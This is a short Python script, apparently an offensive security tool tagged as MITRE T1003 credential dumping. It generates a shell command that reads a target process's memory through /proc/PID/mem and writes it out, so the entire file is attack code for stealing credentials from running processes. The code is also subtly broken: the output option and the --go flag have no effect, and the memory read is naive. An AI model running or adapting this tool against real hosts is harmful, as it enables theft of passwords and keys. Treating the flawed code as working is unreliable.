#!/usr/bin/env python3
"""Credential dumping via /proc/PID/mem (T1003 OS Credential Dumping).

Prints the dump command. Pass --go to mark it as ready to run. Stdlib only.
"""

from __future__ import annotations

import argparse
import json
from typing import Any

TOOL = "hashdump"
TECHNIQUE = "T1003"
TACTIC = "Credential Access"


def parse_args(argv: list[str] | None = None) -> argparse.Namespace:
    p = argparse.ArgumentParser(
        prog="hashdump.py",
        description="Credential dumping via /proc/PID/mem (dry-run by default)",
    )
    p.add_argument("--target", required=True, help="target host")
    p.add_argument("--pid", type=int, required=True, help="target process PID to dump")
    p.add_argument(
        "--output",
        default="/proc/self/fd/1",
        help="dump output path",
    )
    p.add_argument(
        "--go",
        action="store_true",
        help="mark as ready to execute",
    )
    p.add_argument("--json", action="store_true", help="emit JSON instead of the raw command")
    return p.parse_args(argv)


def command_for(target: str, pid: int, output: str = "/proc/self/fd/1") -> str:
    return (
        f"python3 - <<'PY'\n"
        f"import os\n"
        f"pid = {pid}\n"
        f"with open(f'/proc/{{pid}}/mem', 'rb') as m, open('{output}', 'wb') as o:\n"
        f"    o.write(m.read())\n"
        f"PY  # dump pid {pid} on {target}"
    )


def execute(target: str, pid: int, go: bool) -> dict[str, Any]:
    result: dict[str, Any] = {
        "tool": TOOL,
        "target": target,
        "pid": pid,
        "go": go,
        "command": command_for(target, pid),
        "technique": TECHNIQUE,
        "tactic": TACTIC,
    }
    if not go:
        result["note"] = "dry-run: command printed, not executed"
        return result
    return result


def main(argv: list[str] | None = None) -> int:
    args = parse_args(argv)
    result = execute(args.target, args.pid, args.go)
    if args.json:
        print(json.dumps(result, indent=2))
    else:
        print(result["command"])
        if not args.go:
            print("# dry-run: pass --go to execute")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
